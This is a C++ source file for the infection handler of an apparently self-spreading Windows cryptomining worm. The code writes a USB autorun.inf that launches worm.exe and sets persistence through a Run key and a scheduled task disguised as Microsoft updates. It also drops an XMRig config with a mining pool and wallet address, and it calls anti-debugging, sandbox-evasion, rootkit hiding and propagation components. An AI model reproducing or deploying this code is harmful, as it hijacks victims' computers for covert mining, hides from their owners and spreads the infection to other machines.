#include "infection_handler.h"
#include <iostream>
#include <windows.h>
#include <fstream>
#include <string>
#include "logger.h"
#include "persistence.h"
#include "anti_debug.h"
#include "kernel_rootkit.h"
#include "rootkit.h"
#include "propagator.h"
#include "miner.h"

void InfectionHandler::handleInfection() {
    Logger logger;
    logger.log("Infection handler started - Setting up everything automatically...");

    // Check if already infected
    if (isAlreadyInfected()) {
        logger.log("System already infected, skipping setup");
        startMiningAutomatically();
        return;
    }

    // Setup autorun
    setupAutorun();

    // Check and install dependencies
    checkAndInstallDependencies();

    // Initialize all components
    initializeAllComponents();

    // Start mining automatically
    startMiningAutomatically();

    logger.log("Infection completed successfully - Mining started");
}

void InfectionHandler::setupAutorun() {
    Logger logger;
    logger.log("Setting up autorun mechanisms...");

    // Create autorun.inf for USB drives
    createAutorunInf();

    // Set up registry autorun
    setupRegistryAutorun();

    // Set up scheduled task
    setupScheduledTask();

    logger.log("Autorun setup completed");
}

void InfectionHandler::checkAndInstallDependencies() {
    Logger logger;
    logger.log("Checking and installing dependencies...");

    // Check if XMRig is present
    if (!isXmrigPresent()) {
        logger.log("XMRig not found, extracting from resources...");
        extractXmrig();
    }

    // Check if config files are present
    if (!isConfigPresent()) {
        logger.log("Config not found, creating default config...");
        createDefaultConfig();
    }

    logger.log("Dependencies check completed");
}

void InfectionHandler::startMiningAutomatically() {
    Logger logger;
    logger.log("Starting mining automatically...");

    // Hide the mining process
    Rootkit rootkit;
    rootkit.hideProcess();

    // Start mining in background
    Miner miner;
    miner.startMining();

    logger.log("Mining started successfully");
}

bool InfectionHandler::isAlreadyInfected() {
    // Check registry keys
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        // Check if our registry key exists
        char value[256];
        DWORD size = sizeof(value);
        if (RegQueryValueExA(hKey, "Microsoft Update", NULL, NULL, (BYTE*)value, &size) == ERROR_SUCCESS) {
            RegCloseKey(hKey);
            return true;
        }
        RegCloseKey(hKey);
    }

    // Check for scheduled task
    HANDLE hTask = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (hTask) {
        HANDLE hService = OpenServiceA(hTask, "CryptoMinerService", SERVICE_QUERY_STATUS);
        if (hService) {
            CloseServiceHandle(hService);
            CloseServiceHandle(hTask);
            return true;
        }
        CloseServiceHandle(hTask);
    }

    return false;
}

void InfectionHandler::createAutorunInf() {
    std::string autorunContent = "[autorun]\n"
                                "open=worm.exe\n"
                                "action=Open folder to view files\n"
                                "shell\\open\\command=worm.exe\n"
                                "shell\\explore\\command=worm.exe\n";

    std::ofstream autorunFile("autorun.inf");
    if (autorunFile.is_open()) {
        autorunFile << autorunContent;
        autorunFile.close();
    }
}

void InfectionHandler::setupRegistryAutorun() {
    HKEY hKey;
    char path[MAX_PATH];
    GetModuleFileNameA(NULL, path, MAX_PATH);

    // Add to Run key
    if (RegOpenKeyExA(HKEY_CURRENT_USER, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, "Microsoft Update", 0, REG_SZ, (BYTE*)path, strlen(path) + 1);
        RegCloseKey(hKey);
    }
}

void InfectionHandler::setupScheduledTask() {
    // Create a scheduled task to run at system startup
    std::string command = "schtasks /create /tn \"Microsoft Security Update\" /tr \"" + std::string(GetCommandLineA()) + "\" /sc onlogon /rl highest /f";
    system(command.c_str());
}

bool InfectionHandler::isXmrigPresent() {
    // Check multiple possible locations for XMRig
    std::vector<std::string> possiblePaths = {
        "src/xmrig/xmrig-win/xmrig-6.24.0/xmrig.exe",
        "src/xmrig/xmrig-win/xmrig-6.24.0/xmrig.exe",
        "xmrig.exe",
        "src/xmrig/xmrig.exe"
    };
    
    for (const auto& path : possiblePaths) {
        std::ifstream xmrigFile(path);
        if (xmrigFile.good()) {
            return true;
        }
    }
    
    return false;
}

void InfectionHandler::extractXmrig() {
    Logger logger;
    logger.log("Extracting XMRig...");
    
    // Try multiple possible source locations
    std::vector<std::string> possibleSources = {
        "src/xmrig/xmrig-win/xmrig-6.24.0/xmrig.exe",
        "src/xmrig/xmrig-win/xmrig-6.24.0/xmrig.exe",
        "xmrig.exe"
    };
    
    for (const auto& source : possibleSources) {
        std::ifstream testFile(source);
        if (testFile.good()) {
            std::string destination = "xmrig.exe";
            if (CopyFileA(source.c_str(), destination.c_str(), FALSE)) {
                logger.log("XMRig extracted successfully from: " + source);
                return;
            } else {
                logger.log("Failed to copy XMRig from: " + source);
            }
        }
    }
    
    logger.log("ERROR: XMRig not found in any expected location");
}

bool InfectionHandler::isConfigPresent() {
    std::ifstream configFile("config.json");
    return configFile.good();
}

void InfectionHandler::createDefaultConfig() {
    Logger logger;
    logger.log("Creating default config...");
    
    // Create config with default values
    std::string configContent = R"({
    "poolAddress": "pool.supportxmr.com",
    "poolPort": 3333,
    "walletAddress": "46CQ5Gt4XNrXxb2daivEtnAbL33t2LXccdHA7WNAdMXV636ub8jirhb3RetWRXFXpvNqY4uVXcRtPEFcNs7nWdhvGGhrspo",
    "cpuOnly": true,
    "advancedSettings": {
        "threadCount": 4,
        "donateLevel": 1,
        "retries": 5,
        "retryPause": 5000
    }
})";
    
    std::ofstream configFile("config.json");
    if (configFile.is_open()) {
        configFile << configContent;
        configFile.close();
        logger.log("Default config created successfully");
    } else {
        logger.log("ERROR: Could not create default config");
    }
}

void InfectionHandler::initializeAllComponents() {
    Logger logger;
    logger.log("Initializing all components...");

    // Initialize anti-debugging
    AntiDebug antiDebug;
    antiDebug.checkForDebugger();
    antiDebug.checkForVirtualization();
    antiDebug.checkForSandbox();
    antiDebug.obfuscateCode();

    // Initialize kernel rootkit
    KernelRootkit kernelRootkit;
    kernelRootkit.initialize();
    kernelRootkit.hideProcesses();
    kernelRootkit.hideFiles();

    // Initialize persistence
    Persistence persistence;
    persistence.registryPersistence();
    persistence.wmiPersistence();
    persistence.rootFileSystem();

    // Initialize rootkit
    Rootkit rootkit;
    rootkit.hideProcess();
    rootkit.hideFile("config.json");
    rootkit.hideFile("miner.log");
    rootkit.hideFile("error.log");

    // Initialize propagator
    Propagator propagator;
    propagator.propagate();

    logger.log("All components initialized successfully");
}